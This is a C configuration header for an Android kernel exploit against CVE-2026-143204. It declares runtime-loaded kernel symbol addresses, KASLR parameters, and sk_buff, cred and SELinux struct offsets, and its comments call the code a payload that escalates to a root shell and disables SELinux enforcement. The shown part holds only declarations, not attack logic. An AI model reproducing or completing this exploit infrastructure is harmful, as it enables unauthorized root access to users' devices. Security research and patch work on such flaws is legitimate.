#ifndef UAR204_CONFIG_H
#define UAR204_CONFIG_H

/* CVE-2026-143204 UAR target parameters, injected at run time.
 * Generated from ic_uar204_target.h of ylh440104/UAR-Android-CVE-2026-143204.
 * Compile-time constants became globals so one binary serves every kernel:
 * the app writes them from the boot image it was told to use. */

#define UAR_SHELL_PATH "/system/bin/sh"
#define UAR_SELINUX_ENFORCE_PATH "/sys/fs/selinux/enforce"
#define UAR_SELINUX_ATTR_PATH "/proc/self/attr/current"

extern unsigned long long UAR_TARGET_CPUS;
extern unsigned long long UAR_KERNEL_TAG;
extern unsigned long long UAR_KASLR_ALIGN;
extern unsigned long long UAR_KASLR_MAX_SLIDE;
extern unsigned long long UAR_STOCK_ANON_PIPE_BUF_OPS;
extern unsigned long long UAR_STOCK_COMMIT_CREDS;
extern unsigned long long UAR_STOCK_NFULNL_LOGGER;
extern unsigned long long UAR_NFULNL_LOGGER_IMAGE_OFF;
extern unsigned long long UAR_STOCK_ROOT_USER;
extern unsigned long long UAR_STOCK_INIT_USER_NS;
extern unsigned long long UAR_STOCK_INIT_UCOUNTS;
extern unsigned long long UAR_STOCK_INIT_GROUPS;
extern unsigned long long UAR_STOCK_SECURITY;
extern unsigned long long UAR_STOCK_SELINUX_STATE;
extern unsigned long long UAR_OFF_SKB_DESTRUCTOR;
extern unsigned long long UAR_OFF_SKB_SK;
extern unsigned long long UAR_OFF_SKB_HEAD;
extern unsigned long long UAR_OFF_SKB_DATA;
extern unsigned long long UAR_OFF_SKB_TRUESIZE;
extern unsigned long long UAR_OFF_SKB_USERS;
extern unsigned long long UAR_OFF_CRED_USAGE;
extern unsigned long long UAR_OFF_CRED_UID;
extern unsigned long long UAR_OFF_CRED_GID;
extern unsigned long long UAR_OFF_CRED_EUID;
extern unsigned long long UAR_OFF_CRED_EGID;
extern unsigned long long UAR_OFF_CRED_FSUID;
extern unsigned long long UAR_OFF_CRED_FSGID;
extern unsigned long long UAR_OFF_CRED_CAP_INH;
extern unsigned long long UAR_OFF_CRED_CAP_PRM;
extern unsigned long long UAR_OFF_CRED_CAP_EFF;
extern unsigned long long UAR_OFF_CRED_CAP_BSET;
extern unsigned long long UAR_OFF_CRED_SECURITY;
extern unsigned long long UAR_OFF_CRED_USER;
extern unsigned long long UAR_OFF_CRED_USER_NS;
extern unsigned long long UAR_OFF_CRED_UCOUNTS;
extern unsigned long long UAR_OFF_CRED_GROUP_INFO;
extern unsigned long long UAR_SIZEOF_CRED;
extern unsigned long long UAR_OFF_SELINUX_SID;
extern unsigned long long UAR_OFF_SELINUX_OSID;
extern unsigned long long UAR_OFF_SELINUX_EXEC_SID;
extern unsigned long long UAR_OFF_SELINUX_ENFORCING;
extern unsigned long long UAR_SIZEOF_TASK_SECURITY;
extern unsigned long long UAR_SELINUX_SID_KERNEL;
extern unsigned long long UAR_SKB_FCLONE_BYTES;
extern unsigned long long UAR_MSG_MSG_HEADER;
extern unsigned long long UAR_FAKE_OBJECT_OFFSET;
extern unsigned long long UAR_MSG_MSG_TYPE_OFFSET;
extern unsigned long long UAR_MSG_SID_PATCH_OFF;
extern unsigned long long UAR_MSG_SID_TARGET_OFF;
extern unsigned long long UAR_CAP_FULLSET;

int uar204_config_load(const char *path);

/* Prints the loaded layout and rejects values that cannot belong to one
 * kernel: a wrong struct offset corrupts memory instead of failing, so the
 * payload checks shape before it touches anything. */
int uar204_layout_validate(void);

#endif
